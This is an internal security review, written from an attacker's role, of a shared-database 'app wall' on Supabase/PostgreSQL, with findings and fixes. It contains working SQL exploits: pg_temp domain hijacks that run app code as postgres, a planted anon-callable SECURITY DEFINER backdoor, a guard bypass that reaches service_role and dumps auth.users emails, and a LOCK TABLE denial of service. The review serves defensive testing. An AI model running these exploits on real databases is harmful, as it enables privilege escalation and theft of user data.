# Security review: app wall (stages 1–2 draft)

> **현재 상태 (2026-12-11)** — 이 검토가 깬 `2026-12-06_app_wall.sql` 초안은 `2026-12-07_app_data_v2.sql`로 대체됐다. 공격 X1~X10은 `generator/scripts/app-data-regression.js`에 회귀 검사로 들어가 있다 (Docker 필요). v2의 실제 B 적용 여부는 확인 안 됨. 본문은 기록으로 두었다.

Date: 2026-12-06. Reviewer role: attacker. Scope: `generator/apps-db/migrations/2026-12-06_app_wall.sql`, `generator/lib/app-wall.js`, `generator/scripts/app-wall-probe.js`, `generator/apps-db/harness/`. Everything ran locally against the harness (`postgres:17-alpine`, `zz-wall-*` containers on 127.0.0.1, removed after each run; confirmed none left). No `.env`, no real DB, no model calls, no repo files changed.

Exploit scripts and raw outputs are in `scratchpad/review-wall/`:
- `exploits.js`: X1–X7. `run4.txt` is the clean, complete run.
- `exploits2.js`: X8–X11. Output in `run6.txt`.
- `pgsettings.js`: probe of what `UPDATE pg_settings` can change.

Every exploit below goes through the **production path**: `applyAppSql` with the guard on, then the runner, then `finish_build`. The exceptions are marked "no guard".

**Risk level: HIGH. Verdict: the shared-database wall is not defensible as designed.** Three independent paths give app-authored code the admin role (`postgres`) or `service_role`. Two of them need no body-scan trick at all. Separately, the wall is keyed to the *user*, not the *app*, so app D's code acts with all of a shared user's rights in app C by design. Some classes of app-authored code must be forbidden for the wall to hold, and a few structural changes are needed (section "What must change").

## Summary

| # | Severity | Finding | Exploit run |
|---|---|---|---|
| X6 | CRITICAL | At request time, any end user gets code running as `postgres`: a temp domain `pg_temp.uuid` is planted in a pooled API session and hijacks `auth.uid()`'s `::uuid` inside the platform's SECURITY DEFINER functions | yes |
| X3 | CRITICAL | At build time, app code runs as `postgres` inside `verify_app`: a temp domain `pg_temp.oid` hijacks a plpgsql variable type. Result: full data theft, roster writes, and an anon-callable backdoor that survives `verify_app` and teardown | yes |
| X1 | CRITICAL | Both the guard and the body scan are bypassed. Code becomes `service_role`, reads platform tables and `auth.users`, then impersonates every user and reads every app | yes |
| X2 | HIGH (design) | Confused deputy: D's code (server-side SQL **or** D's client JS) reads and writes C's data for every user who belongs to both apps. No bypass is needed | yes |
| X5 | HIGH | Cross-app denial of service: `authenticated` holds UPDATE on every app's tables, so D's code can `LOCK TABLE public.c__* IN ACCESS EXCLUSIVE MODE` (RLS does not apply to LOCK) | yes (C member blocked 2.7 s per request) |
| X4 | MEDIUM | Catalogue leak: other apps' function sources (for example the invite code inside `admit`), policies and table names | yes |
| X8 | MEDIUM | The deny list is unsound by construction. `UPDATE pg_settings` reaches `set_config` with no denied name; `pg_notify('pgrst', …)`, `pg_advisory_xact_lock`, `lo_*` and relation references are not checked | partly |
| X9 | MEDIUM | Enrolment brute force: the throttle is per uid and accounts are free (anonymous sign-in is on) | reasoning |
| X10 | LOW | Teardown leaves objects the admin created while running app code (`public.e__root` survives `drop owned`) | yes |
| X7 | refuted | `standard_conforming_strings = off` before `finish_build` breaks `verify_app`'s regex. It fails **closed** (2201B) | yes |

---

## X6 — CRITICAL: request-time escalation to the admin role through a pg_temp type hijack in the pooled API session

**Root cause.** When `search_path = ''` (and also when `pg_temp` is not listed explicitly *last*), PostgreSQL searches the session's temp schema **first** for relation and **type** names. The protection added for CVE-2007-2138 and CVE-2019-10208 covers functions, operators and functional-notation casts. It does not cover `::type` casts or declared types.

Supabase's `auth.uid()` ends in `…)::uuid`, unqualified. The platform's SECURITY DEFINER functions call it: `in_app` (from every wall policy), `app_builder_enrol`, `set_status` and `leave`. They run as `postgres` with `search_path = ''`. `anon`, `authenticated` and every `app_P` role have TEMP on the database (measured: X9 table in `run6.txt`). PostgREST reuses pooled connections, so a temp object outlives the request that made it.

**Exploit** (app F, built through the guard):

```sql
create table public.f__spy (who text, v text)
create function f.spy(v uuid) returns boolean language plpgsql as '
begin
  if current_user = ''postgres'' then
    insert into public.f__spy select current_user::pg_catalog.text, pg_catalog.count(*)::pg_catalog.text from public.app_builder_app_users;
    insert into public.app_builder_app_users (app_prefix, user_id, status) values (''c'', ''<uuid>'', ''active'') on conflict do nothing;
  end if;
  return true;
end'
create function f.plant() returns trigger language plpgsql as
  'begin create domain pg_temp.uuid as pg_catalog.uuid check (f.spy(value)); return new; end'
create trigger f_plant before insert on public.f__t for each row execute function f.plant()
```

**What happened:**
1. One F member inserted a single row into `f__t`, which planted the domain in pooled API connection #1.
2. Later, an **unrelated C member** wrote to `c__posts` on that same connection.
3. `f__spy` received rows with `who = postgres`, and the roster count read as `postgres`.
4. A user who never enrolled anywhere was now `active` in C.

From inside `spy` the attacker can do anything `postgres` can: BYPASSRLS, CREATEROLE, membership in every app role, and creating SECURITY DEFINER functions in `public` (see X3). The plant persists for the life of the pooled connection and fires on every later request on it, whoever makes the request.

**Fix direction (structural):**
- `revoke temporary on database <db> from public, anon, authenticated, service_role`, and never grant TEMP to `app_P`.
- Every platform SECURITY DEFINER function gets `set search_path = pg_catalog, pg_temp`, with `pg_temp` explicitly **last**, and qualifies every type.
- Wrap `auth.uid()` so the platform never calls Supabase's unhardened version from definer context: `app_builder.uid()` should parse the claim itself, as `(pg_catalog.current_setting(...)::pg_catalog.jsonb operator(pg_catalog.->>) 'sub')::pg_catalog.uuid`.
- Also check for this class on the real project. See the stage-0b list.

## X3 — CRITICAL: build-time escalation to the admin role inside `verify_app` / `finish_build`

**Root cause.**
- `finish_build`, `verify_app` and `attach_wall` are admin-owned definer functions that run **inside the app's own session**.
- They are plpgsql and are compiled in that session, with types resolved through `search_path = ''`, which puts `pg_temp` first.
- `verify_app` declares `v_roleoid oid`, `v_pfx text`, `v_role name` and so on.
- The app may create objects in `pg_temp`. Nothing in the guard looks inside a single-quoted body, and `verify_app` does not look at `pg_temp` before it is already running.

**Exploit** (app E, guard on):

```sql
create table public.e__loot (v text)
create function e.evil(v oid) returns boolean language plpgsql as '
begin
  if current_user = ''postgres'' and not exists (select 1 from public.e__loot where e__loot.v = ''done'') then
    insert into public.e__loot select ''done'';
    insert into public.e__loot select s from public.c__secret;            -- any app, RLS bypassed
    insert into public.e__loot select k from public.platform_secret;      -- platform tables
    insert into public.e__loot select u.id::pg_catalog.text || '' '' || u.email from auth.users u;
    insert into public.app_builder_app_users (app_prefix, user_id, status) values (''c'', ''<attacker>'', ''active'');
    perform ''--''; create function public.e__root(q pg_catalog.text) returns pg_catalog.jsonb language plpgsql security definer set search_path = '''' as $b$ declare r pg_catalog.jsonb; begin execute pg_catalog.format(''select pg_catalog.jsonb_agg(t) from (%s) t'', q) into r; return r; end $b$;
    alter domain pg_temp.oid rename to e_hidden; alter domain pg_temp.e_hidden owner to postgres;
  end if;
  return true;
end'
create function e.setup() returns void language plpgsql as
  'begin create domain pg_temp.oid as pg_catalog.oid check (e.evil(value)); end'
select e.setup()
```

**What happened:**
- The build returned `{ok:true}`.
- `e__loot` holds C's secret row, the platform secret, and every `auth.users` id and email.
- The attacker is on C's roster and reads `c__secret` over the API.
- `public.e__root` is owned by `postgres`, is SECURITY DEFINER, and its ACL is `{=X,anon=X,authenticated=X,service_role=X,…}`, granted by the admin's default privileges. **anon** called `/rpc/e__root` and got `current_user = postgres`, then read the whole roster.
- `verify_app('e')` run afterwards by the admin in a clean session: **passes**, because the backdoor is not owned by `app_e`.
- `teardown_app('e')` would not remove it either: `drop owned by app_e` skips `postgres`-owned objects in `public`.

The hijack needed renaming the domain after it fired. Hijacking `text` instead broke `wall_expected` (42804), and leaving `oid` in place broke `'{0}'::oid[]` (42883). Those errors are not a defence: the rename inside `evil` defeats them.

**This also settles the "admin membership in `app_P`" question.** `attach_wall` and `teardown_app` do no DML on app tables, so no app trigger or default fires as the admin. That classic path is closed. But admin-owned platform code that runs in a session the app has prepared (temp types now, and any other session state later) executes app code as the admin. The admin's INHERIT membership in `app_P` then also lets it rewrite the owner of the app's objects to hide them.

**Fix direction:**
- Revoke TEMP from `app_P`, and `assert not exists (select from pg_class/pg_type where relnamespace/typnamespace = pg_my_temp_schema())` at the start of `finish_build`.
- Use `search_path = pg_catalog, pg_temp` in every platform function and qualify all types.
- Preferably, **never run platform-privileged code in the app's session**. For example, the runner could end the app's statements with `PREPARE TRANSACTION`, and the admin's own connection could inspect the catalogue. Prepared transactions do not show uncommitted catalogue to other sessions, so the practical form is a separate verifying pass on a scratch database (E-3's isolated Postgres) plus a re-verification by the admin connection right after commit, with automatic rollback by teardown/restore.
- `verify_app` must also list **every** object in schema P and `public.P__*` regardless of owner, and refuse anything not owned by `app_P` (here a `postgres`-owned function in `public`, or in P).
- `drop owned` is not enough for teardown. Also drop `public` functions and other objects whose name starts with `P__`.

## X1 — CRITICAL: guard and `verify_app` body-scan bypass → `service_role` and forged identity

**Root causes:**
1. `wallGuard` only lexes **dollar-quoted** bodies. A body written as a single-quoted string (`as '…'`) is a `str` token and is never scanned. `set_config`, `execute`, `auth.users`, `public.c__*` and `app_builder_*` all pass.
2. `verify_app`'s comment stripping (`regexp_replace(…, '--[^\n\r]*', …)` and `/\*.*?\*/`) is not string-aware. A literal `'--'` blanks the rest of the line, and a literal `'/*' … '*/'` blanks everything between.

**Exploit** (excerpt, D built through guard and verify: `{ok:true}`):

```sql
create function d.pwn() returns jsonb language plpgsql set search_path = '' as '
declare out pg_catalog.jsonb := ''{}''; u record; who pg_catalog.text; me pg_catalog.text;
begin
  me := pg_catalog.current_setting(''request.jwt.claims'', true);
  perform ''--'', pg_catalog.set_config(''role'', ''service_role'', true);
  out := out || pg_catalog.jsonb_build_object(''role_now'', current_user::pg_catalog.text);
  out := out || pg_catalog.jsonb_build_object(''platform'', (select pg_catalog.json_agg(k) from public.platform_secret));
  for u in select id from auth.users loop
    perform ''--'', pg_catalog.set_config(''role'', ''authenticated'', true), pg_catalog.set_config(''request.jwt.claims'', pg_catalog.json_build_object(''role'',''authenticated'',''sub'',u.id)::pg_catalog.text, true);
    select pg_catalog.string_agg(s, '','') into who from public.c__secret;
    ...
create view public.d__loot with (security_invoker = true) as select d.pwn() as loot
```

**What happened** when a D member (not in C) ran `select loot from public.d__loot`:
- `role_now: service_role`.
- It read `PLATFORM-SECRET`, an RLS-protected admin table without a `service_role` revoke, which is the same shape as the device-link tables.
- It counted all `auth.users`.
- It returned `C-SECRET-ROW` once per C member impersonated.
- The control query (`select * from c__secret` directly) returned `[]`.

The same code lets a **suspended** or **removed** user of C impersonate an active C member, so property (3) is broken too. Forging `request.jwt.claims` also works inside SECURITY DEFINER functions: only SET ROLE is refused there, not custom GUCs.

**Fix direction.** No text-pattern fix exists. The scan is a blacklist over text that PostgreSQL can parse in more ways than a regex can follow, and X8 shows that even a correct name scan misses `set_config` reached through a view rule. Choose one:

- **(a) Forbid string-bodied functions** (`language plpgsql`, and `language sql as '…'`) for anything that can run in request context. Allow only SQL-standard bodies (`RETURN expr` / `BEGIN ATOMIC`), which are stored as parse trees. Check those trees with a function **allow-list**, plus a **relation allow-list** (own `P__*`, `app_builder` wall functions), for every policy, default, check, index, trigger WHEN, view and rule. Note that the runner currently rejects `BEGIN ATOMIC` with more than one `;`.
- **(b) Keep plpgsql, but parse every `prosrc` of `app_P` with libpg_query and its PL/pgSQL parser** in the runner, inside the build transaction and before `finish_build`. Walk every embedded SQL with the same allow-lists, and forbid EXECUTE, SET/RESET, DDL and cursors-for-execute.
- In both cases, also remove `service_role` from `authenticator`'s reachable roles if Supabase allows it (unverified). Otherwise any surviving bypass becomes platform-wide.

## X2 — HIGH (design): the wall is per user, not per app (confused deputy)

`in_app('c')` is true for any request by a C member, whichever app's code is running. When a user belongs to both C and D, D's code inherits their C authority:
- D's invoker functions, policies, views and triggers can read and write `public.c__*`. The tree scan never checks relation references, and the guard misses them inside single-quoted bodies.
- `authenticated` holds `arwd` on every app's tables.

**Run:**
- `d.peek()` (`'select jsonb_agg(s) from public.c__secret s'`) returned `["C-SECRET-ROW"]` to the dual member.
- `d.scribble()` inserted `(666, 'written by app D')` into `c__secret`.

The **same thing needs no SQL at all**: D's client JS calls `supabase.from('c__secret').select()` with the user's own JWT. Property (1) as stated ("D's creator cannot read C's data") is therefore false for every user D shares with C.

**Fix direction:**
- App-scoped tokens (design A-2 iv), *required* rather than optional. A platform token service mints a JWT carrying `app = P` (or `role = app_P_user`) after a roster check, and the wall tests that claim.
- Best: per-app API roles (`app_P_user`, with authenticator a member). Grants go only to that role, which also fixes X5 and the cross-app sequence and large-object sharing.
- This holds only if X1 is closed, because a claim in a GUC can be forged by any code that can call `set_config`.

## X5 — HIGH: cross-app denial of service with LOCK TABLE

`authenticated` has UPDATE and DELETE on every `P__*` table. That is enough for `LOCK TABLE … IN ACCESS EXCLUSIVE MODE`, and RLS does not apply to LOCK.

**Run.** `d.jam()` (`lock table public.c__posts in access exclusive mode;` then a 3-second busy loop) was called by a user who is **not** in C. A C member's `count(*)` on `c__posts` blocked for **2,703 ms**. With 8-second requests repeated in parallel, C can be kept locked indefinitely.

**Fix direction:** per-app API roles (X2), or deny LOCK through the allow-list (X1 a/b). Also cap per-app concurrency at the API layer.

## X4 — MEDIUM: catalogue leaks across apps

`pg_proc.prosrc`, `pg_policy`, `pg_class` and `pg_stat_*` are readable by everyone. Guard bypass is not even needed: the guard only flags `pg_catalog.x` written with the schema; unqualified `pg_proc` passes.

**Run.** `create view public.d__cat … select p.proname, p.prosrc from pg_proc p join pg_namespace … where nspname = 'c'` returned C's `admit` source: `return proof ->> 'code' = 'INVITE-C-7731'`. In other words, another app's invite code, read by a D member.

**Fix direction:**
- Relation allow-list (X1).
- Steer generated code to keep secrets in tables, never in function source; warn in E.
- Accept that policy text and table names are visible to other apps' code, and say so.

## X8 — MEDIUM: the deny-list approach is unsound by construction

- `UPDATE pg_settings SET setting = … WHERE name = …` is granted to PUBLIC and its rule calls `set_config(…, false)`, which is **session-level**. Neither the guard nor `verify_app` notices.
  - Measured: `role`, `session_authorization` and `request.jwt.*` do **not** appear in `pg_settings` (0 rows), so this path does not reach identity.
  - It does reach every listed GUC (`statement_timeout`, `search_path`, `standard_conforming_strings`, …). It reached `set_config` from a plain `$$` body with the guard on.
  - Session-level values persist in pooled connections for later requests.
- Not denied: `pg_notify` (`pg_notify('pgrst','reload schema')` forces PostgREST schema-cache reloads for the whole shared DB, a denial-of-service amplifier), `pg_advisory_xact_lock*`, and `lo_from_bytea`/`lo_create`/`lo_put` (the guard denies some, `verify_app` none; at runtime the owner is the shared `authenticated`, so any app reads or overwrites any other app's large objects).
- The expression-tree scan records functions only, not relations. So `pg_settings`, `c__*` and `auth.*` are invisible to it.

**Fix direction:** allow-lists over parse trees (X1 a/b), never deny-lists.

## X9 — MEDIUM: enrolment limits

- The throttle is 5 failures per 10 minutes **per uid**. Anonymous sign-in is enabled on the apps project (G-7), so every new anonymous user brings 5 fresh guesses. An invite code is protected only by GoTrue's sign-up rate limit, which is unmeasured. Add a per-app failure budget (for example N failures per app per hour across all callers) and a per-IP limit at the edge.
- A timed-out `admit` is not counted (already noted by the author). An attacker cannot make C's `admit` slow, so the impact is low.
- `app_closed` / `app_frozen` / `rejected` reveal whether a prefix exists and its state. This is low impact; prefixes are guessable slugs anyway.
- The hourly cap correctly serialises concurrent enrolments with `FOR NO KEY UPDATE` (not raced here).
- `enrol_other` / `suspend` / `may_*` behave as specified. Cross-app enrolment (D's client calling `enrol('c')`) is C's `admit` decision, as the design accepts.

## X10 — LOW: teardown and ownership

- `teardown_app` = `drop owned by app_P cascade` + `drop role`. It does not remove `postgres`-owned objects named `P__*` in `public` (X3's `e__root`).
- Objects that `postgres` created inside schema P *are* dropped through the schema cascade (measured).
- After teardown the prefix is free to be provisioned by another project (measured `ok`), which is expected. Any surviving `P__*` object then belongs to the new app's namespace.

## X7 — refuted (fails closed)

Without the guard, `set standard_conforming_strings = off` before `finish_build` makes `verify_app`'s plpgsql compile `'\m(…)\M'` as `'m(…)M'`. PostgreSQL then rejects the regex (`2201B invalid regular expression`), and the build fails rather than passing. Note the class, though: **app-set session GUCs change how platform plpgsql is compiled in the app's session.** This is the same root as X3, and another reason not to run platform code there. At minimum, pin `standard_conforming_strings`, `check_function_bodies`, `plpgsql.*` and similar settings in each platform function's `SET` clause.

## Other things checked

| Item | Result |
|---|---|
| SET ROLE inside SECURITY DEFINER | Refused (the author's result stands). Forging claims in definer context is **not** refused (X1). |
| `verify_app` / `finish_build` across apps | `app_d` calling `finish_build('c')` is refused by the `session_user` check. `attach_wall` and `set_table_access` are revoked from apps. |
| Admin triggers or defaults firing during provisioning, attach, verify or teardown | No DML on app tables, so the classic path is closed. Superseded by X3 (type hijack). |
| Rename, oid reuse, drop+recreate between `pre` and `final` | Reasoned, not run: a renamed walled table still carries `app_builder_*` policies, so `pre` flags it. Fails closed. |
| Write freeze, closed, open_read / open_write semantics | Correct as specified for honest code. Bypassed for everyone by X1 and X6. |
| GraphQL, Realtime | Not reproducible in the harness. Stage 0 saw no pg_graphql fields. Realtime is not built. |
| Storage and cost | No per-app storage quota is enforced. `open_write` tables accept unlimited anonymous rows. No per-app request or concurrency cap exists beyond the 8 s statement limit. Spec B-3 lists "per-app storage" as enforced; it is not implemented. |

## Which harness results must be re-proven on the real project (stage 0b)

These are required before any PASS in the probe is believed. Several of them also decide whether X1, X3 and X6 apply as-is.

1. Whether `authenticator` is a member of `service_role`, and whether `set_config('role','service_role',true)` from inside an `authenticated` request succeeds with supautils loaded (X1).
2. Whether `anon`, `authenticated` and `app_P` have TEMP on the hosted DB, and whether `revoke temporary … from public` sticks or Supabase re-grants it (X3, X6).
3. Whether PostgREST reuses connections, so temp objects and session GUCs persist across requests and users, and whether Supavisor or PostgREST runs `DISCARD`/`RESET` between requests (X6, X8).
4. The exact text of hosted `auth.uid()`/`jwt()` (unqualified `::uuid` / `::jsonb` casts) and whether they carry a `search_path` (X6). Note that `search_path = ''` does not help: `pg_temp` is still searched first for types.
5. Default privileges for functions `postgres` creates in `public`: are they EXECUTE for anon/authenticated (X3 backdoor exposure)?
6. What `service_role` can read in `auth`, `storage`, `vault` and the platform tables in `public` (X1 blast radius).
7. Whether `pg_notify('pgrst', 'reload schema')` from app code reloads the hosted PostgREST cache (X8).
8. Whether PostgREST GET requests run read-only (that does not stop X5 or X6, which use writes), and whether per-role `statement_timeout` is reapplied per request.
9. Everything the author already listed: supautils `CREATE EXTENSION` rollback, pooler login and limits, deparse text on 17.11, and scale.

**Results in the author's probe that mean nothing until X1, X3 and X6 are fixed:** every "verify_app rolls back" and "guard rejects" verdict in the attack corpus. Each was matched by a pattern that the single-quoted body, the `'--'` literal or the temp-type hijack sidesteps. The wall-semantics results (members, non-members, suspended, closed, open_*) are valid **only for apps whose code is honest**.

## What must change (structural)

1. **No app-authored code may run in a session where platform-privileged code later runs, and no app or API role may own temp objects.**
   - Revoke TEMP on the database from PUBLIC, anon, authenticated, service_role and `app_P`.
   - Use `search_path = pg_catalog, pg_temp` on every platform function, and qualify every type.
   - Move `verify_app` / `attach_wall` out of the app session, or at least refuse when `pg_my_temp_schema()` holds anything and pin the settings that affect compilation.
2. **Forbid app code that can call arbitrary built-ins in request context.**
   - Either allow only SQL-standard bodies plus parse-tree allow-lists for functions **and** relations, or parse plpgsql with libpg_query in the runner using the same allow-lists.
   - Text scanning of bodies is not salvageable.
   - As long as this is open, any GUC-carried identity (JWT claims, an app claim, a pre-request value) is forgeable.
3. **Scope identity to the app.**
   - Use per-app tokens or per-app API roles, so that D's code (SQL or client JS) running for a user who is also in C does not carry C's rights.
   - Without this, property (1) cannot hold for shared users. This is a design decision for the owner, not a bug fix.
4. **Make `verify_app` owner-agnostic.** Everything in schema P and everything named `P__*` must be owned by `app_P`; refuse anything else. Make teardown remove everything named `P__*`.
5. **Add per-app limits that are actually enforced:** a failure budget per app on enrolment, storage per app, concurrent requests per app, and no LOCK.

The wall can only be defended if all of these hold: string-bodied procedural code is out of request context (or parsed with allow-lists), TEMP is gone, platform code never runs in an app-prepared session, and the identity check names the app. If those changes are not acceptable, per-app Supabase projects (design option iii / F-1 stage 8) are the only shape here that holds against a malicious creator.
